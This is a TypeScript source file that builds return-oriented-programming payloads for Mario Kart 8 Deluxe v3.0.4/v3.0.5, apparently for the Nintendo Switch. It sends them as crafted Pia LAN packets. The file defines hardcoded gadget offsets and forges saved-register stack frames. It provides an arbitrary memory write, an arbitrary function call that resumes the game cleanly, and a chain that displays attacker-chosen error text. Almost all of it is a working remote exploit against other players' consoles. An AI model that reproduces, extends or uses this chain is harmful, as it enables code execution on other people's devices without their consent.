/**
 * MK8DX v3.0.4 / v3.0.5 B-1 ROP payload builder.
 *
 * Unified version-agnostic chain (agent311 §2.3.1): instead of the shifted
 * main `call3` / `parkRet` gadgets, the B-1 payload uses unchanged SDK gadgets
 * (sdk_base = main + 0x1a49000 is identical for v3.0.4 and v3.0.5):
 *   - call gadget: sdk+0x39a068 (`mov x0,x19; blr x20; ... ldp x29,x30,[sp,#0x10];
 *     ldp x20,x19,[sp],#0x20; ret`)
 *   - park loop:   sdk+0x23794 (`b .`)
 *   - ShowApplicationError = sdk+0x11a770 = main+0x1b63770
 *   - storeX20 = main+0x73c40, scratch = main+0x129b000
 * This makes the B-1 payload byte-identical for v3.0.4 and v3.0.5 with the
 * same main_base/text and lets --version auto use one unified v3 profile.
 *
 * Pure buffer manipulation only; no sockets or timers in this module.
 */

import { MAX_APPLICATION_ERROR_TEXT } from "../../core/constants.ts";
import { checkU64 } from "../../core/check.ts";
import {
  buildApplicationErrorArg,
  maxTextLengthForStoreBudget,
  type ApplicationErrorArgBuild
} from "../../core/error_arg.ts";
import { protoHeader } from "../../core/wire.ts";
import type { VersionProfile } from "../types.ts";
import { buildPlainPiaPacket } from "./packets.ts";
import { V304_CHAIN, V304_PROFILE } from "./profile.ts";

/** Unchanged SDK gadget offsets used by the unified v3 chain. */
export const V3_SDK_CALL_GADGET_OFFSET = 0x39a068;
export const V3_SDK_PARK_LOOP_OFFSET = 0x23794;

/** Survivable clean-return B-1 geometry (agent312 §2.3/§2.4). */
export const V3_SURVIVABLE_INNER_LEN = 0x390;
export const V3_SURVIVABLE_BODY_LEN = 0x3a8;
export const V3_SURVIVABLE_RAW_LEN = 0x3e4;

export interface V304B1BuildOptions {
  profile?: VersionProfile;
  /** Diagnostic main-relative scratch override (default profile scratch 0x129b000). */
  scratchOffset?: bigint;
}

export interface V304B1BuildResult {
  payload: Buffer;
  innerLen: number;
  bodyLen: number;
  rawLen: number;
  storeCount: number;
  maxStores: number;
  stores: ApplicationErrorArgBuild["stores"];
  textBytes: Buffer;
  scratch: bigint;
  showApplicationError: bigint;
  park: bigint;
  storeGadget: bigint;
  /** Unified SDK call gadget (sdk+0x39a068) used as x30 after the last store. */
  call3Gadget: bigint;
  /** Survivable clean-return V3-A/V3-B fields (agent312 §2.3/§2.4). */
  survivableWrite?: boolean;
  survivableCall?: boolean;
  writeValue?: bigint;
  writeAddr?: bigint;
  writeAddrRelative?: bigint;
  callTarget?: bigint;
  callTargetRelative?: bigint;
  callArg?: bigint;
  popG2?: bigint;
}

export interface V304SurvivableWriteOptions extends V304B1BuildOptions {
  /** Optional main-relative (or absolute) write destination; defaults to profile scratch. */
  writeAddr?: bigint | number;
}

export interface V304SurvivableCallOptions extends V304B1BuildOptions {}

function requireOffset(value: number | undefined, name: string, profile: VersionProfile): number {
  if (value === undefined) {
    throw new Error(`Profile ${profile.id} does not define required offset ${name}`);
  }
  return value;
}

function resolveV3Target(mainBase: bigint, value: bigint | number, label: string): { abs: bigint; rel: bigint } {
  const raw = BigInt(value);
  if (raw < 0n) {
    throw new RangeError(`${label} must be non-negative, got ${raw}`);
  }
  const rel = mainBase > 0n && raw >= mainBase ? raw - mainBase : raw;
  if ((rel & 7n) !== 0n && label.includes("write")) {
    throw new RangeError(`${label} must be 8-byte aligned, got main+0x${rel.toString(16)}`);
  }
  return { abs: checkU64(mainBase + rel, label), rel };
}

function unifiedV3Gadgets(
  mainBase: bigint,
  profile: VersionProfile
): { call3Gadget: bigint; park: bigint; sdkBase: bigint } {
  const sdkBase = checkU64(mainBase + BigInt(profile.sdkBaseFromMain), "sdk base");
  const call3Gadget = checkU64(sdkBase + BigInt(V3_SDK_CALL_GADGET_OFFSET), "v3 SDK call gadget");
  const park = checkU64(sdkBase + BigInt(V3_SDK_PARK_LOOP_OFFSET), "v3 SDK park loop");
  return { call3Gadget, park, sdkBase };
}

/** Maximum ASCII text length (bytes) that fits the v3.0.4 B-1 store budget with both fields populated. */
export function maxTextLengthV304B1(): number {
  return maxTextLengthForStoreBudget(V304_CHAIN.b1MaxStores);
}

function assembleV304B1(
  stores: ReadonlyArray<{ offset: number; value: bigint }>,
  mainBase: bigint,
  profile: VersionProfile,
  textBytes: Buffer,
  scratchOffset?: bigint
): V304B1BuildResult {
  checkU64(mainBase, "mainBase");
  const maxStores = V304_CHAIN.b1MaxStores;
  if (stores.length < 1) {
    throw new RangeError("v3.0.4 B-1 payload requires at least one ApplicationErrorArg qword store");
  }
  if (stores.length > maxStores) {
    throw new RangeError(
      `v3.0.4 B-1 payload requires ${stores.length} qword store frames, but the 0x${V304_CHAIN.b1MaxInnerLen.toString(16)} ` +
        `inner payload fits at most ${maxStores} stores`
    );
  }
  const abs = (offset: bigint | number, name: string): bigint => checkU64(mainBase + BigInt(offset), name);
  const scratchRelative = scratchOffset ?? BigInt(profile.offsets.scratch);
  const S = abs(scratchRelative, "scratch");
  const storeGadgetRelative = requireOffset(profile.offsets.storeX20, "storeX20", profile);
  const storeGadget = abs(storeGadgetRelative, "store gadget");
  const { call3Gadget, park } = unifiedV3Gadgets(mainBase, profile);
  const showApp = abs(profile.offsets.showApplicationError, "ShowApplicationError");

  const N = stores.length;
  const innerLen = V304_CHAIN.b1InnerLenBase + V304_CHAIN.b1StoreFrameSize * N;
  if (innerLen > V304_CHAIN.b1MaxInnerLen) {
    throw new RangeError(
      `v3.0.4 B-1 inner_len 0x${innerLen.toString(16)} exceeds max 0x${V304_CHAIN.b1MaxInnerLen.toString(16)}`
    );
  }
  const bodyLen = innerLen + V304_CHAIN.b1LanHeaderLen;
  const rawLen = V304_CHAIN.outerHeaderLen + V304_CHAIN.protoHeaderLen + bodyLen;
  if (rawLen > V304_CHAIN.maxRawLen) {
    throw new RangeError(
      `v3.0.4 B-1 raw length 0x${rawLen.toString(16)} exceeds max 0x${V304_CHAIN.maxRawLen.toString(16)}`
    );
  }

  const payload = Buffer.alloc(innerLen);
  const U = V304_CHAIN.b1PayloadUBase;
  const storeAddr = (index: number): bigint => {
    const offset = stores[index].offset;
    if (!Number.isInteger(offset) || offset < 0) {
      throw new RangeError(`Invalid ApplicationErrorArg store offset: ${offset}`);
    }
    return checkU64(S + BigInt(offset), "store address");
  };

  // Saved handler registers at B+0x320..B+0x367.
  // B+0x320..0x323 remains zero -> post-copy length check fails -> direct epilogue.
  payload.writeBigUInt64LE(showApp, 0x338); // saved x22 (unused by SDK call gadget; harmless)
  payload.writeBigUInt64LE(stores[0].value, 0x348); // saved x20 = store #0 value
  payload.writeBigUInt64LE(storeAddr(0), 0x350); // saved x19 = store #0 address
  payload.writeBigUInt64LE(storeGadget, 0x360); // saved x30 = store gadget

  // Frames for stores #1..N-1 at U+(i-1)*0x20.
  for (let i = 1; i < N; i += 1) {
    const base = U + (i - 1) * V304_CHAIN.b1StoreFrameSize;
    payload.writeBigUInt64LE(stores[i].value, base + 0x00);
    payload.writeBigUInt64LE(storeAddr(i), base + 0x08);
    payload.writeBigUInt64LE(storeGadget, base + 0x18);
  }

  // Post-last-store frame at U+(N-1)*0x20: x20=ShowApp (call target), x19=S (arg0),
  // x29=0, x30=unified SDK call gadget.
  const postFrame = U + (N - 1) * V304_CHAIN.b1StoreFrameSize;
  payload.writeBigUInt64LE(showApp, postFrame + 0x00);
  payload.writeBigUInt64LE(S, postFrame + 0x08);
  payload.writeBigUInt64LE(0n, postFrame + 0x10);
  payload.writeBigUInt64LE(call3Gadget, postFrame + 0x18);

  // Final frame Q = U + N*0x20: SDK call gadget reads x29=[Q+0x10], x30=[Q+0x18]=park.
  // inner_len keeps the v3.0.x formula 0x3b8+0x20N; the old Q+0x48 park slot stays zero.
  const Q = U + N * V304_CHAIN.b1StoreFrameSize;
  if (Q + V304_CHAIN.b1CallFrameSize !== innerLen) {
    throw new Error(
      `Internal error: B-1 frame end 0x${(Q + V304_CHAIN.b1CallFrameSize).toString(16)} != inner_len 0x${innerLen.toString(16)}`
    );
  }
  payload.writeBigUInt64LE(0n, Q + 0x10);
  payload.writeBigUInt64LE(park, Q + 0x18);
  payload.writeBigUInt64LE(0n, Q + 0x48);

  return {
    payload,
    innerLen,
    bodyLen,
    rawLen,
    storeCount: N,
    maxStores,
    stores: stores.map((store) => ({ offset: store.offset, value: store.value })),
    textBytes,
    scratch: S,
    showApplicationError: showApp,
    park,
    storeGadget,
    call3Gadget
  };
}

/**
 * Build the v3 V3-A clean arbitrary 8-byte write B-1 payload (agent312 §2.3):
 * exactly inner_len=0x390, body=0x3a8, raw=0x3e4.
 * - payload[0x320..0x323]=0 forces the handler direct epilogue
 * - saved B+0x348 x20 = value, B+0x350 x19 = absolute target, B+0x360 x30 =
 *   storeX20 (main+0x73c40)
 * - U=B+0x368: U+0x00..0x17 = 0, U+0x18 = popG2 (main+0x10cc), U+0x20.. = 0
 * StoreX20 writes then loads x30=popG2 at SP=U+0x20, which restores the
 * genuine update registers from the untouched U+0x30..0x58 frame and returns
 * to normal update (main+0x96bc5c/0x96bc74).
 *
 * `writeAddrRelative` is main-relative (default profile scratch offset);
 * callers may pass options as the third argument instead.
 */
export function buildV304B1SurvivableWritePayload(
  mainBase: bigint,
  value: bigint,
  writeAddrRelative?: bigint | number | V304SurvivableWriteOptions,
  options: V304SurvivableWriteOptions = {}
): V304B1BuildResult {
  let opts = options;
  let addrArg: bigint | number | undefined;
  if (typeof writeAddrRelative === "object" && writeAddrRelative !== null) {
    opts = { ...options, ...writeAddrRelative };
    addrArg = writeAddrRelative.writeAddr;
  } else {
    addrArg = writeAddrRelative;
  }
  const profile = opts.profile ?? V304_PROFILE;
  checkU64(mainBase, "mainBase");
  const valueChecked = checkU64(value, "v3 V3-A write value");
  const abs = (offset: bigint | number, name: string): bigint => checkU64(mainBase + BigInt(offset), name);
  const scratchRelative = opts.scratchOffset !== undefined ? opts.scratchOffset : BigInt(profile.offsets.scratch);
  const addrInput = addrArg !== undefined ? addrArg : scratchRelative;
  const resolvedWrite = resolveV3Target(mainBase, addrInput, "v3 V3-A write address");
  const writeAddrRel = resolvedWrite.rel;
  const writeAddr = resolvedWrite.abs;
  const storeGadgetRelative = requireOffset(profile.offsets.storeX20, "storeX20", profile);
  const storeGadget = abs(storeGadgetRelative, "store gadget");
  const popG2 = abs(profile.offsets.popG2, "popG2");
  const { call3Gadget, park } = unifiedV3Gadgets(mainBase, profile);
  const S = abs(scratchRelative, "scratch");
  const showApp = abs(profile.offsets.showApplicationError, "ShowApplicationError");

  const innerLen = V3_SURVIVABLE_INNER_LEN;
  const bodyLen = V3_SURVIVABLE_BODY_LEN;
  const rawLen = V3_SURVIVABLE_RAW_LEN;
  if (innerLen > V304_CHAIN.b1MaxInnerLen || rawLen > V304_CHAIN.maxRawLen) {
    throw new RangeError(
      `v3 V3-A payload too large: inner_len=0x${innerLen.toString(16)} raw=0x${rawLen.toString(16)}`
    );
  }
  const payload = Buffer.alloc(innerLen);
  payload.writeUInt32LE(0, 0x320); // force direct epilogue
  payload.writeBigUInt64LE(valueChecked, 0x348); // saved x20 = value
  payload.writeBigUInt64LE(writeAddr, 0x350); // saved x19 = absolute target
  payload.writeBigUInt64LE(storeGadget, 0x360); // saved x30 = storeX20
  const U = V304_CHAIN.b1PayloadUBase;
  payload.writeBigUInt64LE(popG2, U + 0x18); // store gadget loads x30 = popG2

  return {
    payload,
    innerLen,
    bodyLen,
    rawLen,
    storeCount: 1,
    maxStores: V304_CHAIN.b1MaxStores,
    stores: [{ offset: 0, value: valueChecked }],
    textBytes: Buffer.alloc(0),
    scratch: S,
    showApplicationError: showApp,
    park,
    storeGadget,
    call3Gadget,
    survivableWrite: true,
    writeValue: valueChecked,
    writeAddr,
    writeAddrRelative: writeAddrRel,
    popG2
  };
}

/**
 * Build the v3 V3-B clean one-argument call B-1 payload (agent312 §2.4):
 * saved x20=B+0x348=absolute function address, x19=B+0x350=x0 argument,
 * x30=B+0x360=unified SDK call gadget (sdk+0x39a068); same U frame with
 * U+0x18=popG2 and U+0x20=0. The target returns normally and execution
 * resumes normal update via popG2.
 */
export function buildV304B1SurvivableCallPayload(
  mainBase: bigint,
  targetFunctionRelative: bigint | number,
  argX0: bigint,
  options: V304SurvivableCallOptions = {}
): V304B1BuildResult {
  const profile = options.profile ?? V304_PROFILE;
  checkU64(mainBase, "mainBase");
  const abs = (offset: bigint | number, name: string): bigint => checkU64(mainBase + BigInt(offset), name);
  const resolvedTarget = resolveV3Target(mainBase, targetFunctionRelative, "v3 V3-B call target");
  const targetRel = resolvedTarget.rel;
  const target = resolvedTarget.abs;
  const arg = checkU64(argX0, "v3 V3-B call argument");
  const scratchRelative = options.scratchOffset !== undefined ? options.scratchOffset : BigInt(profile.offsets.scratch);
  const S = abs(scratchRelative, "scratch");
  const storeGadgetRelative = requireOffset(profile.offsets.storeX20, "storeX20", profile);
  const storeGadget = abs(storeGadgetRelative, "store gadget");
  const popG2 = abs(profile.offsets.popG2, "popG2");
  const { call3Gadget, park } = unifiedV3Gadgets(mainBase, profile);
  const showApp = abs(profile.offsets.showApplicationError, "ShowApplicationError");

  const innerLen = V3_SURVIVABLE_INNER_LEN;
  const bodyLen = V3_SURVIVABLE_BODY_LEN;
  const rawLen = V3_SURVIVABLE_RAW_LEN;
  if (innerLen > V304_CHAIN.b1MaxInnerLen || rawLen > V304_CHAIN.maxRawLen) {
    throw new RangeError(
      `v3 V3-B payload too large: inner_len=0x${innerLen.toString(16)} raw=0x${rawLen.toString(16)}`
    );
  }
  const payload = Buffer.alloc(innerLen);
  payload.writeUInt32LE(0, 0x320); // force direct epilogue
  payload.writeBigUInt64LE(target, 0x348); // saved x20 = call target
  payload.writeBigUInt64LE(arg, 0x350); // saved x19 = x0
  payload.writeBigUInt64LE(call3Gadget, 0x360); // saved x30 = unified SDK call gadget
  const U = V304_CHAIN.b1PayloadUBase;
  payload.writeBigUInt64LE(popG2, U + 0x18); // call gadget loads x30 = popG2

  return {
    payload,
    innerLen,
    bodyLen,
    rawLen,
    storeCount: 0,
    maxStores: V304_CHAIN.b1MaxStores,
    stores: [],
    textBytes: Buffer.alloc(0),
    scratch: S,
    showApplicationError: showApp,
    park,
    storeGadget,
    call3Gadget,
    survivableCall: true,
    callTarget: target,
    callTargetRelative: targetRel,
    callArg: arg,
    popG2
  };
}

export const buildV304B1CleanWritePayload = buildV304B1SurvivableWritePayload;
export const buildV304B1CleanCallPayload = buildV304B1SurvivableCallPayload;

/**
 * Build the v3 B-1 inner payload (`B` buffer at handler stack B = U-0x368)
 * containing the saved-register frame, N qword-store frames and the unified
 * SDK call gadget frame that invokes `nn::err::ShowApplicationError(S)` and
 * parks.
 *
 * Preflight rejects non-ASCII text, text needing more than 13 stores, and
 * inner/body/raw lengths beyond the 0x56c / 0x490 / 0x5c0 limits before any
 * network I/O.
 */
export function buildV304B1Payload(
  text: string,
  mainBase: bigint,
  options: V304B1BuildOptions = {}
): V304B1BuildResult {
  const profile = options.profile ?? V304_PROFILE;
  checkU64(mainBase, "mainBase");
  const { stores, textBytes } = buildApplicationErrorArg(text);
  const maxStores = V304_CHAIN.b1MaxStores;
  if (stores.length > maxStores) {
    const maxSupported = maxTextLengthV304B1();
    throw new RangeError(
      `Text ${JSON.stringify(text)} (${textBytes.length} bytes) requires ${stores.length} qword store frames, ` +
        `but the v3.0.4 B-1 inner payload (max 0x${V304_CHAIN.b1MaxInnerLen.toString(16)} = 0x${V304_CHAIN.b1InnerLenBase.toString(16)} ` +
        `+ 0x${V304_CHAIN.b1StoreFrameSize.toString(16)} per store) fits at most ${maxStores} stores. ` +
        `Maximum ASCII text writing both dialog and full-screen messages is ${maxSupported} bytes. ` +
        `The ApplicationErrorArg fields themselves hold up to 0x${MAX_APPLICATION_ERROR_TEXT.toString(16)} bytes, ` +
        `but the qword-store ROP chain is frame-limited.`
    );
  }
  return assembleV304B1(stores, mainBase, profile, textBytes, options.scratchOffset);
}

/**
 * Lower-level variant for tests/diagnostics: assemble the B-1 payload from an
 * explicit list of ApplicationErrorArg qword stores (1..13).
 */
export function buildV304B1PayloadFromStores(
  stores: ReadonlyArray<{ offset: number; value: bigint }>,
  mainBase: bigint,
  profile: VersionProfile = V304_PROFILE,
  scratchOffset?: bigint
): V304B1BuildResult {
  return assembleV304B1(stores, mainBase, profile, Buffer.alloc(0), scratchOffset);
}

/**
 * Wrap a v3.0.4 B-1 inner payload in a plaintext Pia type-1 packet:
 * outer type-1 header + protocol header (flags 0x05, body len = 0x18+inner_len,
 * proto 0x4400) + LAN type-6 body header ([0]=6, [0x14..0x17]=BE32(inner_len))
 * + payload at 0x54.
 */
export function buildV304B1Packet(payload: Buffer): Buffer {
  if (payload.length > V304_CHAIN.b1MaxInnerLen) {
    throw new RangeError(
      `v3.0.4 B-1 inner payload 0x${payload.length.toString(16)} exceeds max 0x${V304_CHAIN.b1MaxInnerLen.toString(16)}`
    );
  }
  const lanBody = Buffer.alloc(V304_CHAIN.b1LanHeaderLen + payload.length);
  lanBody[0] = 6;
  lanBody.writeUInt32BE(payload.length, 0x14);
  payload.copy(lanBody, V304_CHAIN.b1LanHeaderLen);
  const proto = protoHeader(lanBody.length, 0x4400, { flags: 0x05, key: 0n, token: 0n });
  const packet = buildPlainPiaPacket(Buffer.concat([proto, lanBody]));
  if (packet.length > V304_CHAIN.maxRawLen) {
    throw new RangeError(
      `v3.0.4 B-1 packet 0x${packet.length.toString(16)} exceeds max raw length 0x${V304_CHAIN.maxRawLen.toString(16)}`
    );
  }
  return packet;
}
